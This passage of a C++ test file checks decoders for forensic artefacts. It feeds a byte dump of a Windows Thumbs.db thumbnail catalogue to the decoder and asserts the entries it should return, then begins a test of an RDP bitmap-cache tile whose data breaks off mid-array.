		0xFE, 0x3F, 0xFD, 0xF0, 0x3F, 0xC6, 0x8F, 0xF8, 0x67, 0xDB, 0x3F, 0xFA, 0x18, 0x67, 0xFF, 0x00,
		0xC0, 0x61, 0xFF, 0x00, 0xC5, 0x51, 0x47, 0xFC, 0x2D, 0xDB, 0x9F, 0xFA, 0x04, 0x43, 0xFF, 0x00,
		0x7F, 0x8F, 0xF8, 0x51, 0xFF, 0x00, 0x08, 0x84, 0x5F, 0xF3, 0xF8, 0xFF, 0x00, 0xF7, 0xC0, 0xFF,
		0x00, 0x1A, 0x3F, 0xE1, 0x9F, 0x6C, 0xFF, 0x00, 0xE8, 0x61, 0x9F, 0xFF, 0x00, 0x01, 0x87, 0xFF,
		0x00, 0x15, 0x45, 0x1F, 0xF0, 0xB7, 0x6E, 0x7F, 0xE8, 0x11, 0x0F, 0xFD, 0xFE, 0x3F, 0xE1, 0x47,
		0xFC, 0x22, 0x11, 0x7F, 0xCF, 0xE3, 0xFF, 0x00, 0xDF, 0x03, 0xFC, 0x68, 0xFF, 0x00, 0x86, 0x7D,
		0xB3, 0xFF, 0x00, 0xA1, 0x86, 0x7F, 0xFC, 0x06, 0x1F, 0xFC, 0x55, 0x15, 0xD3, 0xF8, 0x37, 0xC6,
		0x52, 0xF8, 0xA6, 0x7B, 0xB8, 0xE4, 0xB2, 0x4B, 0x71, 0x02, 0xAB, 0x02, 0xB2, 0x16, 0xCE, 0x49,
		0xF6, 0x1E, 0x95, 0x97, 0xAC, 0xE8, 0xCB, 0xA5, 0x47, 0x0B, 0x2C, 0xC6, 0x4F, 0x30, 0x91, 0xCA,
		0xE3, 0x18, 0xAE, 0x23, 0xE2, 0x37, 0xC3, 0x98, 0x3C, 0x0B, 0x6B, 0x61, 0x2C, 0x5A, 0x8C, 0x97,
		0x66, 0xE9, 0xDD, 0x48, 0x78, 0x82, 0x6D, 0xDA, 0x07, 0xB9, 0xF5, 0xA2, 0xBA, 0xEA, 0xC8, 0xAF,
		0x3F, 0xA2, 0x8A, 0x28, 0xA2, 0xBC, 0xC3, 0xE3, 0x07, 0xFC, 0xC1, 0xBF, 0xED, 0xB7, 0xFE, 0xD3,
		0xAE, 0xA3, 0xC1, 0xFF, 0x00, 0xF2, 0xFB, 0xFF, 0x00, 0x00, 0xFF, 0x00, 0xD9, 0xAB, 0xDB, 0xFF,
		0x00, 0x67, 0x9F, 0xF9, 0x98, 0xFF, 0x00, 0xED, 0xD7, 0xFF, 0x00, 0x6A, 0xD1, 0x5E, 0x61, 0x5D,
		0x45, 0x7B, 0x75, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14,
		0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x15, 0xE9, 0x3F, 0x08, 0x7F, 0xE3, 0xF3, 0x55,
		0xFF, 0x00, 0xAE, 0x71, 0xFF, 0x00, 0x36, 0xAE, 0x6B, 0xC5, 0xFF, 0x00, 0xEA, 0x2D, 0x7F, 0xDE,
		0x6F, 0xE4, 0x2B, 0xC6, 0x7F, 0x68, 0x2F, 0xF9, 0x07, 0x68, 0x7F, 0xF5, 0xDA, 0x5F, 0xE4, 0xB4,
		0x57, 0xAA, 0xD7, 0x29, 0x5E, 0x11, 0x45, 0x14, 0x51, 0x45, 0x79, 0x87, 0xC6, 0x0F, 0xF9, 0x83,
		0x7F, 0xDB, 0x6F, 0xFD, 0xA7, 0x5D, 0x47, 0x83, 0xFF, 0x00, 0xE5, 0xF7, 0xFE, 0x01, 0xFF, 0x00,
		0xB3, 0x57, 0xB7, 0xFE, 0xCF, 0x3F, 0xF3, 0x31, 0xFF, 0x00, 0xDB, 0xAF, 0xFE, 0xD5, 0xA2, 0xBC,
		0xC2, 0xBA, 0x8A, 0xF6, 0xEA, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2,
		0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x2B, 0xD2, 0x7E, 0x10, 0xFF, 0x00,
		0xC7, 0xE6, 0xAB, 0xFF, 0x00, 0x5C, 0xE3, 0xFE, 0x6D, 0x5C, 0xD7, 0x8B, 0xFF, 0x00, 0xD4, 0x5A,
		0xFF, 0x00, 0xBC, 0xDF, 0xC8, 0x57, 0x8C, 0xFE, 0xD0, 0x5F, 0xF2, 0x0E, 0xD0, 0xFF, 0x00, 0xEB,
		0xB4, 0xBF, 0xC9, 0x68, 0xAF, 0x55, 0xAE, 0x52, 0xBC, 0x22, 0x8A, 0x28, 0xA2, 0x8A, 0xF3, 0x0F,
		0x8C, 0x1F, 0xF3, 0x06, 0xFF, 0x00, 0xB6, 0xDF, 0xFB, 0x4E, 0xBA, 0x8F, 0x07, 0xFF, 0x00, 0xCB,
		0xEF, 0xFC, 0x03, 0xFF, 0x00, 0x66, 0xAF, 0x6E, 0xFD, 0x9E, 0xBF, 0xE6, 0x63, 0xFF, 0x00, 0xB7,
		0x5F, 0xFD, 0xAB, 0x45, 0x79, 0x79, 0x65, 0x1D, 0x58, 0x0F, 0xC6, 0xBA, 0x29, 0x2E, 0xED, 0xA2,
		0x62, 0xB2, 0x5C, 0x44, 0x8C, 0x3A, 0x86, 0x70, 0x08, 0xAF, 0x67, 0x96, 0xFA, 0xD2, 0x07, 0x29,
		0x2D, 0xD4, 0x11, 0xB0, 0xE0, 0xAB, 0x48, 0x01, 0x14, 0x50, 0x59, 0x47, 0x52, 0x28, 0x7B, 0xBB,
		0x68, 0xFE, 0xFD, 0xC4, 0x4B, 0xDF, 0x97, 0x03, 0xFC, 0xF5, 0x14, 0x3D, 0xF5, 0x9C, 0x5F, 0xEB,
		0x2E, 0xE0, 0x4E, 0x9F, 0x7A, 0x40, 0x3A, 0xFF, 0x00, 0xFA, 0xC7, 0xE7, 0x45, 0x01, 0x95, 0xBA,
		0x10, 0x7E, 0x86, 0x88, 0x6E, 0xAD, 0xEE, 0x18, 0xAC, 0x37, 0x11, 0x48, 0xC0, 0x64, 0x84, 0x70,
		0x48, 0x19, 0xC7, 0x6F, 0x70, 0x7F, 0x2A, 0x58, 0x2F, 0x6D, 0x6E, 0x98, 0xAD, 0xBD, 0xCC, 0x32,
		0xB0, 0x19, 0x22, 0x39, 0x03, 0x10, 0x33, 0x8E, 0xDE, 0xE0, 0xFE, 0x54, 0x52, 0xD4, 0xD5, 0x3D,
		0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x15, 0xE9, 0x3F, 0x08,
		0x7F, 0xE3, 0xF3, 0x55, 0xFF, 0x00, 0xAE, 0x71, 0xFF, 0x00, 0x36, 0xAE, 0x6B, 0xC5, 0xFF, 0x00,
		0xEA, 0x2D, 0x7F, 0xDE, 0x6F, 0xE4, 0x2B, 0xC6, 0x7F, 0x68, 0x2F, 0xF9, 0x07, 0x68, 0x7F, 0xF5,
		0xDA, 0x5F, 0xE4, 0xB4, 0x57, 0xAA, 0xD7, 0x29, 0x5E, 0x11, 0x45, 0x14, 0x51, 0x45, 0x79, 0x87,
		0xC6, 0x0F, 0xF9, 0x83, 0x7F, 0xDB, 0x6F, 0xFD, 0xA7, 0x5D, 0x47, 0x83, 0xFF, 0x00, 0xE5, 0xF7,
		0xFE, 0x01, 0xFF, 0x00, 0xB3, 0x57, 0xB7, 0xFE, 0xCF, 0x3F, 0xF3, 0x31, 0xFF, 0x00, 0xDB, 0xB7,
		0xFE, 0xD5, 0xA2, 0xBC, 0xB8, 0xA2, 0x92, 0x49, 0x5E, 0x4D, 0x74, 0x12, 0x58, 0xDA, 0xCB, 0x2B,
		0x49, 0x24, 0x08, 0xCE, 0xD8, 0xCB, 0x11, 0xC9, 0xC7, 0x4A, 0xF6, 0x49, 0x74, 0xDB, 0x29, 0xE6,
		0x69, 0x65, 0xB6, 0x8D, 0xA4, 0x6C, 0x6E, 0x62, 0x39, 0x38, 0xE9, 0x45, 0x1B, 0x14, 0xF5, 0x51,
		0x48, 0xD6, 0x16, 0xAE, 0x58, 0xB4, 0x08, 0xC5, 0xBA, 0xE7, 0x9C, 0xF6, 0xFE, 0x94, 0x8F, 0xA6,
		0x59, 0x49, 0xBF, 0x7D, 0xBA, 0x36, 0xFC, 0x06, 0xDD, 0xCE, 0x78, 0xC7, 0xF4, 0xA2, 0x80, 0x8A,
		0xBC, 0x80, 0x07, 0xD2, 0x9D, 0x6F, 0x65, 0x6D, 0x6A, 0x49, 0x82, 0x14, 0x8F, 0x23, 0x1F, 0x28,
		0xED, 0x4E, 0xB6, 0xD3, 0xED, 0x2C, 0xD8, 0x9B, 0x6B, 0x74, 0x88, 0x91, 0xB7, 0xE5, 0x18, 0xE3,
		0xAD, 0x14, 0xEA, 0x9E, 0xAC, 0xD1, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45,
		0x14, 0x51, 0x5E, 0x93, 0xF0, 0x87, 0xFE, 0x3F, 0x35, 0x5F, 0xFA, 0xE7, 0x1F, 0xF3, 0x6A, 0xE6,
		0xBC, 0x5F, 0xFE, 0xA2, 0xD7, 0xFD, 0xE6, 0xFE, 0x42, 0xBC, 0x67, 0xF6, 0x82, 0xFF, 0x00, 0x90,
		0x76, 0x87, 0xFF, 0x00, 0x5D, 0xA5, 0xFE, 0x4B, 0x45, 0x7A, 0xAD, 0x72, 0x95, 0xE1, 0x14, 0x51,
		0x45, 0x14, 0x57, 0x98, 0x7C, 0x60, 0xFF, 0x00, 0x98, 0x37, 0xFD, 0xB6, 0xFF, 0x00, 0xDA, 0x75,
		0xD4, 0x78, 0x3F, 0xFE, 0x5F, 0x7F, 0xE0, 0x1F, 0xFB, 0x35, 0x7B, 0x7F, 0xEC, 0xF3, 0xFF, 0x00,
		0x33, 0x1F, 0xFD, 0xBA, 0xFF, 0x00, 0xED, 0x5A, 0x2B, 0xCC, 0x2B, 0xA8, 0xAF, 0x6E, 0xA2, 0x8A,
		0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28,
		0xA2, 0x8A, 0x28, 0xA2, 0xBD, 0x27, 0xE1, 0x0F, 0xFC, 0x7E, 0x6A, 0xBF, 0xF5, 0xCE, 0x3F, 0xE6,
		0xD5, 0xCD, 0x78, 0xBF, 0xFD, 0x45, 0xAF, 0xFB, 0xCD, 0xFC, 0x85, 0x78, 0xCF, 0xED, 0x05, 0xFF,
		0x00, 0x20, 0xED, 0x0F, 0xFE, 0xBB, 0x4B, 0xFC, 0x96, 0x8A, 0xF5, 0x5A, 0xE5, 0x2B, 0xC2, 0x28,
		0xA2, 0x8A, 0x28, 0xAE, 0x63, 0xC6, 0x1E, 0x0F, 0xFF, 0x00, 0x84, 0xB3, 0xEC, 0x5F, 0xE9, 0xFF,
		0x00, 0x65, 0xFB, 0x36, 0xFF, 0x00, 0xF9, 0x63, 0xBF, 0x76, 0xED, 0xBF, 0xED, 0x0C, 0x7D, 0xDF,
		0xD6, 0xB5, 0x34, 0x7D, 0x63, 0xFB, 0x27, 0xCE, 0xFD, 0xC7, 0x9B, 0xE6, 0xED, 0xFE, 0x3D, 0xB8,
		0xC6, 0x7D, 0x8F, 0xAD, 0x76, 0xFF, 0x00, 0x0F, 0x3E, 0x21, 0xFF, 0x00, 0xC2, 0x07, 0xFD, 0xA5,
		0xFF, 0x00, 0x12, 0xBF, 0xB7, 0x7D, 0xB7, 0xCA, 0xFF, 0x00, 0x97, 0x8F, 0x2B, 0x66, 0xCD, 0xFF,
		0x00, 0xEC, 0xB6, 0x73, 0xBF, 0xDB, 0xA5, 0x15, 0xCB, 0xFF, 0x00, 0xC2, 0x9F, 0xFF, 0x00, 0xA8,
		0xEF, 0xFE, 0x4A, 0x7F, 0xF6, 0x75, 0xA9, 0xFF, 0x00, 0x09, 0x87, 0xFD, 0x38, 0xFF, 0x00, 0xE4,
		0x6F, 0xFE, 0xC6, 0xBB, 0x8F, 0xF8, 0x68, 0x6F, 0xFA, 0x95, 0xFF, 0x00, 0xF2, 0xA1, 0xFF, 0x00,
		0xDA, 0xA8, 0xA3, 0xFE, 0x14, 0xFF, 0x00, 0xFD, 0x47, 0x7F, 0xF2, 0x53, 0xFF, 0x00, 0xB3, 0xA3,
		0xFE, 0x13, 0x0F, 0xFA, 0x71, 0xFF, 0x00, 0xC8, 0xDF, 0xFD, 0x8D, 0x1F, 0xF0, 0xD0, 0xDF, 0xF5,
		0x2B, 0xFF, 0x00, 0xE5, 0x43, 0xFF, 0x00, 0xB5, 0x51, 0x47, 0xFC, 0x29, 0xFF, 0x00, 0xFA, 0x8E,
		0xFF, 0x00, 0xE4, 0xA7, 0xFF, 0x00, 0x67, 0x47, 0xFC, 0x26, 0x1F, 0xF4, 0xE3, 0xFF, 0x00, 0x91,
		0xBF, 0xFB, 0x1A, 0x3F, 0xE1, 0xA1, 0xBF, 0xEA, 0x57, 0xFF, 0x00, 0xCA, 0x87, 0xFF, 0x00, 0x6A,
		0xA2, 0x8F, 0xF8, 0x53, 0xFF, 0x00, 0xF5, 0x1D, 0xFF, 0x00, 0xC9, 0x4F, 0xFE, 0xCE, 0x8F, 0xF8,
		0x4C, 0x3F, 0xE9, 0xC7, 0xFF, 0x00, 0x23, 0x7F, 0xF6, 0x34, 0x7F, 0xC3, 0x43, 0x7F, 0xD4, 0xAF,
		0xFF, 0x00, 0x95, 0x0F, 0xFE, 0xD5, 0x45, 0x1F, 0xF0, 0xA7, 0xFF, 0x00, 0xEA, 0x3B, 0xFF, 0x00,
		0x92, 0x9F, 0xFD, 0x9D, 0x1F, 0xF0, 0x98, 0x7F, 0xD3, 0x8F, 0xFE, 0x46, 0xFF, 0x00, 0xEC, 0x68,
		0xFF, 0x00, 0x86, 0x86, 0xFF, 0x00, 0xA9, 0x5F, 0xFF, 0x00, 0x2A, 0x1F, 0xFD, 0xAA, 0x8A, 0x3F,
		0xE1, 0x4F, 0xFF, 0x00, 0xD4, 0x77, 0xFF, 0x00, 0x25, 0x3F, 0xFB, 0x3A, 0x3F, 0xE1, 0x30, 0xFF,
		0x00, 0xA7, 0x1F, 0xFC, 0x8D, 0xFF, 0x00, 0xD8, 0xD1, 0xFF, 0x00, 0x0D, 0x0D, 0xFF, 0x00, 0x52,
		0xBF, 0xFE, 0x54, 0x3F, 0xFB, 0x55, 0x14, 0x7F, 0xC2, 0x9F, 0xFF, 0x00, 0xA8, 0xEF, 0xFE, 0x4A,
		0x7F, 0xF6, 0x74, 0x7F, 0xC2, 0x61, 0xFF, 0x00, 0x4E, 0x3F, 0xF9, 0x1B, 0xFF, 0x00, 0xB1, 0xA3,
		0xFE, 0x1A, 0x1B, 0xFE, 0xA5, 0x7F, 0xFC, 0xA8, 0x7F, 0xF6, 0xAA, 0x28, 0xFF, 0x00, 0x85, 0x3F,
		0xFF, 0x00, 0x51, 0xDF, 0xFC, 0x94, 0xFF, 0x00, 0xEC, 0xE8, 0xFF, 0x00, 0x84, 0xC3, 0xFE, 0x9C,
		0x7F, 0xF2, 0x37, 0xFF, 0x00, 0x63, 0x47, 0xFC, 0x34, 0x37, 0xFD, 0x4A, 0xFF, 0x00, 0xF9, 0x50,
		0xFF, 0x00, 0xED, 0x54, 0x57, 0x4B, 0xE1, 0x0F, 0x06, 0x7F, 0xC2, 0x2B, 0x35, 0xD4, 0x9F, 0x6F,
		0xFB, 0x57, 0x9E, 0xAA, 0xB8, 0xF2, 0x76, 0x6D, 0xC1, 0x3F, 0xED, 0x1C, 0xF5, 0xAC, 0xDD, 0x63,
		0x5A, 0xFE, 0xD5, 0x48, 0x97, 0xEC, 0xFE, 0x57, 0x96, 0x49, 0xFB, 0xFB, 0xB3, 0x9F, 0xC0, 0x57,
		0x17, 0xF1, 0x07, 0xE2, 0x47, 0xFC, 0x27, 0x76, 0xD6, 0x30, 0xFF, 0x00, 0x64, 0xFD, 0x87, 0xEC,
		0xAE, 0xED, 0x9F, 0xB4, 0x79, 0xBB, 0xB7, 0x01, 0xFE, 0xCA, 0xE3, 0xA5, 0x15, 0xD5, 0x56, 0x4D,
		0x70, 0x94, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45,
		0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x51, 0x45, 0x14,
		0x51, 0x45, 0x14, 0x51, 0x45, 0x14, 0x57, 0xFF, 0xD9, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x0C, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x60, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00,
		0x50, 0x01, 0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x60, 0x00, 0x00, 0x00, 0xFF, 0xD8, 0xFF, 0xC0,
		0x00, 0x14, 0x08, 0x00, 0x60, 0x00, 0x40, 0x04, 0x52, 0x11, 0x00, 0x47, 0x11, 0x00, 0x42, 0x11,
		0x00, 0x41, 0x11, 0x00, 0xFF, 0xDA, 0x00, 0x0E, 0x04, 0x52, 0x00, 0x47, 0x00, 0x42, 0x00, 0x41,
		0x00, 0x00, 0x3F, 0x00, 0xF2, 0x7A, 0xF2, 0x7A, 0xF4, 0x8A, 0xF9, 0xFE, 0x8A, 0x28, 0xA2, 0x8A,
		0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28,
		0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2,
		0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A,
		0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28,
		0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2,
		0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A,
		0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28,
		0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2,
		0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A,
		0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28,
		0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2,
		0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A,
		0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28,
		0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2,
		0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A,
		0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28,
		0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2,
		0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0x8A, 0x28, 0xA2, 0xBF, 0xFF, 0xD9, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x10, 0x00, 0x06, 0x00, 0x02, 0x00, 0x00, 0x00, 0x60, 0x00, 0x00, 0x00, 0x60, 0x00, 0x00, 0x00,
		0x2C, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x4B, 0x3F, 0x0F, 0x61, 0x5D, 0xDD, 0x01,
		0x57, 0x00, 0x41, 0x00, 0x43, 0x00, 0x54, 0x00, 0x48, 0x00, 0x55, 0x00, 0x4D, 0x00, 0x42, 0x00,
		0x2E, 0x00, 0x4A, 0x00, 0x50, 0x00, 0x47, 0x00, 0x00, 0x00, 0x00, 0x00, 0x28, 0x00, 0x00, 0x00,
		0x02, 0x00, 0x00, 0x00, 0x00, 0x4B, 0x3F, 0x0F, 0x61, 0x5D, 0xDD, 0x01, 0x57, 0x00, 0x41, 0x00,
		0x43, 0x00, 0x52, 0x00, 0x45, 0x00, 0x44, 0x00, 0x2E, 0x00, 0x4A, 0x00, 0x50, 0x00, 0x47, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
	};
	std::vector<ThumbsDbEntry> t;
	check(decodeThumbsDb(file, t) && t.size() == 2 && t[0].index == 1 && t[0].name == L"WACTHUMB.JPG"
	      && t[0].width == 96 && t[0].height == 72 && t[0].image.size() == 1869 && t[0].image[0] == 0xFF && t[0].image[1] == 0xD8
	      && t[1].name == L"WACRED.JPG" && t[1].width == 64 && t[1].height == 96 && t[1].image.size() == 336
	      && (((ULONGLONG)t[0].sourceModifiedUtc.dwHighDateTime << 32) | t[0].sourceModifiedUtc.dwLowDateTime) == 134366235340000000ULL,
	      "Thumbs.db: catalogue and thumbnails as olefile reads them");
	std::vector<uint8_t> cut(file.begin(), file.begin() + 1024);
	std::vector<ThumbsDbEntry> none;
	check(!decodeThumbsDb(cut, none) || none.empty(), "Thumbs.db: a file cut short read past its end");
}

/* A bcache22.bmc of the client of Windows XP SP1 (test VM, session to
   Windows Server 2012 R2): two real tiles of it — a 64 × 64 one with text
   (its first slot, padded as the client pads it) and a 32 × 64 one, last of
   the file. The first is confronted with bmc-tools (ANSSI), the second, whose
   rows are 32 pixels long where bmc-tools assumes 64, with what it shows:
   the uniform blue of the logon screen. */
void rdpBmcCache() {
	const std::vector<uint8_t> textTile = {
		0x7A, 0xC7, 0x0C, 0x9C, 0xB4, 0x61, 0xB2, 0x1D, 0x40, 0x00, 0x40, 0x00, 0x6F, 0x04, 0x00, 0x00,
		0x19, 0x00, 0x00, 0x00, 0xC0, 0x2C, 0xC8, 0x08, 0x84, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8,
		0x08, 0xF0, 0x4F, 0x05, 0x8B, 0x09, 0x11, 0x4D, 0x3A, 0x50, 0x63, 0x13, 0x7C, 0x54, 0x84, 0xC8,
		0x08, 0xC8, 0x08, 0x4D, 0x3A, 0x0C, 0x32, 0x6D, 0x42, 0x4D, 0x3A, 0x00, 0x0E, 0x92, 0x6A, 0x19,
		0x4D, 0x3A, 0xB2, 0x6B, 0x74, 0x84, 0x57, 0xA5, 0x9B, 0xCE, 0x7E, 0xEF, 0xFF, 0xFF, 0xFF, 0xFF,
		0xFF, 0xFF, 0xFF, 0xFF, 0xBB, 0xD6, 0xC8, 0x08, 0xC8, 0x08, 0x50, 0x63, 0x30, 0x5B, 0x54, 0x84,
		0x74, 0x84, 0x00, 0x08, 0x86, 0x8E, 0x42, 0xB2, 0x6B, 0xD5, 0x94, 0x98, 0xAD, 0x9B, 0xCE, 0xDF,
		0xFF, 0x6B, 0xFF, 0xFF, 0x02, 0x85, 0x2D, 0x32, 0x33, 0x7C, 0x91, 0x63, 0xE9, 0x08, 0x10, 0x53,
		0x00, 0x06, 0x82, 0xFF, 0xFF, 0xC8, 0x08, 0x71, 0xFF, 0xFF, 0x02, 0x60, 0x0B, 0xC8, 0x08, 0x00,
		0x83, 0x83, 0x0C, 0x32, 0x4D, 0x3A, 0x0C, 0x32, 0x08, 0x84, 0x6A, 0x19, 0x4D, 0x3A, 0x4D, 0x3A,
		0x2A, 0x11, 0x06, 0x88, 0x6A, 0x19, 0x4D, 0x3A, 0x0C, 0x32, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08,
		0x0C, 0x32, 0x4D, 0x3A, 0x00, 0x02, 0x85, 0x09, 0x11, 0xBF, 0xF7, 0xFF, 0xFF, 0xFF, 0xFF, 0x4A,
		0x19, 0x07, 0x84, 0x16, 0x9D, 0xFF, 0xFF, 0xFF, 0xFF, 0x33, 0x7C, 0x06, 0x88, 0xD2, 0x6B, 0xFF,
		0xFF, 0xBB, 0xD6, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xBB, 0xD6, 0xFF, 0xFF, 0x00, 0x02, 0x85,
		0xEF, 0x52, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x0F, 0x53, 0x07, 0x83, 0x3D, 0xE7, 0xFF, 0xFF,
		0xFF, 0xFF, 0xD0, 0x30, 0xCA, 0xC9, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x85, 0x16, 0x9D,
		0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x16, 0x9D, 0x06, 0x85, 0x0C, 0x32, 0xFF, 0xFF, 0xFF, 0xFF,
		0xFF, 0xFF, 0xBF, 0xF7, 0xD6, 0xC1, 0x19, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x85, 0x3D, 0xE7,
		0xFF, 0xFF, 0x77, 0xAD, 0xFF, 0xFF, 0x3D, 0xE7, 0x06, 0x86, 0x33, 0x7C, 0xFF, 0xFF, 0x5A, 0xC6,
		0x7E, 0xEF, 0xFF, 0xFF, 0xEF, 0x52, 0x00, 0x0E, 0x92, 0x0C, 0x32, 0xFF, 0xFF, 0xFF, 0xFF, 0xCC,
		0x29, 0xBF, 0xF7, 0xFF, 0xFF, 0x0C, 0x32, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8,
		0x08, 0xF9, 0xB5, 0xFF, 0xFF, 0x33, 0x7C, 0x77, 0xAD, 0xFF, 0xFF, 0x16, 0x9D, 0x00, 0x0E, 0x92,
		0x33, 0x7C, 0xFF, 0xFF, 0xBB, 0xD6, 0xC8, 0x08, 0xF9, 0xB5, 0xFF, 0xFF, 0x33, 0x7C, 0xC8, 0x08,
		0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0x09, 0x11, 0xBF, 0xF7, 0xFF, 0xFF, 0x6D, 0x42, 0x91, 0x6B,
		0xFF, 0xFF, 0x3D, 0xE7, 0x00, 0x0E, 0x93, 0x5A, 0xC6, 0xFF, 0xFF, 0x95, 0x8C, 0xC8, 0x08, 0xD2,
		0x6B, 0xFF, 0xFF, 0xF9, 0xB5, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xC8, 0x08, 0xEF, 0x52, 0xFF,
